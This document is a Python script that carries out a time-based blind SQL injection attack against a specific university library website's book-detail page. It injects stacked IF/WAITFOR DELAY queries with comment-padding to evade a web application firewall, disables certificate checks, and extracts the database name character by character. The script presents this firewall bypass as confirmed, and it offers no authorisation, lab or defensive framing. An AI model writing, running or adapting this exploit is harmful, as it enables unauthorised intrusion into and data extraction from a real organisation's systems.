#!/usr/bin/env python3
"""
Extract database name using Time-Based Blind SQL injection (WAF Bypass)
"""

import requests
import time
import string
import sys

# Disable warnings
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

BASE_URL = "http://library.binus.ac.id/Collections/Book_detail.aspx"
BASE_ID = "201409032"
HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36"
}

def check_payload(payload):
    """
    Returns True if the payload caused a delay (True condition), False otherwise.
    """
    # Construct the full URL with the payload
    # We use the confirmed bypass: ';WAITFOR DELAY '0:0:3'--
    # The payload passed here should be the CONDITION to check.
    # Format: '; IF (CONDITION) WAITFOR DELAY '0:0:3'--
    
    full_payload = f"{BASE_ID}';IF({payload})WAITFOR/**/DELAY/**/'0:0:3'--"
    
    try:
        start_time = time.time()
        requests.get(BASE_URL, params={"id": full_payload}, headers=HEADERS, timeout=20, verify=False)
        end_time = time.time()
        
        duration = end_time - start_time
        if duration >= 3:
            return True
        return False
    except requests.exceptions.ReadTimeout:
        # Timeout usually means the delay worked (if timeout < delay, but here timeout is 20)
        # But if it actually timed out, it's > 20s, so definitely True
        return True
    except Exception as e:
        # Connection reset or other errors mean WAF blocked or network issue
        # print(f"[-] Error: {e}")
        return False

def extract_db_name():
    print("[*] Starting Time-Based Blind Extraction (DB_NAME)...")
    
    db_name = ""
    # Guess length first? Or just go until null. Let's assume max 20 chars.
    for i in range(1, 21):
        found_char = False
        print(f"[*] Extracting char {i}...", end='', flush=True)
        
        for char in string.ascii_letters + string.digits + "._-":
            # Payload: ASCII(SUBSTRING(DB_NAME(), i, 1)) = ASCII(char)
            # We use UNICODE() or ASCII()
            # WAF might block 'ASCII', let's try direct comparison first: SUBSTRING(DB_NAME(), i, 1) = 'c'
            # But 'c' needs quotes.
            # Let's use ASCII value to avoid quotes in comparison if possible, or just standard.
            
            # Payload: UNICODE(SUBSTRING(DB_NAME(),{i},1))={ord(char)}
            condition = f"UNICODE(SUBSTRING(DB_NAME(),{i},1))={ord(char)}"
            
            if check_payload(condition):
                db_name += char
                print(f" Found: {char}")
                found_char = True
                break
            else:
                # Optional: print dot for progress
                # print(".", end='', flush=True)
                pass
        
        if not found_char:
            print(" No more chars found (or blocked).")
            break
            
    return db_name

def main():
    print("="*60)
    print("Time-Based Blind SQLi Tool (WAF Bypass)")
    print("Target: " + BASE_URL)
    print("="*60)
    
    # Verify connectivity and delay first
    print("[*] Verifying delay mechanism...")
    if check_payload("1=1"):
        print("[+] Delay verified! (1=1 caused delay)")
    else:
        print("[-] Delay failed. WAF might be blocking 'IF' or 'WAITFOR'.")
        # Try without IF just to be sure
        # But we need IF for extraction.
        # Let's continue anyway, maybe just the check failed.
    
    db_name = extract_db_name()
    
    if db_name:
        print(f"\n[+] DATABASE NAME: {db_name}")
    else:
        print("\n[-] Failed to extract database name.")

if __name__ == "__main__":
    main()
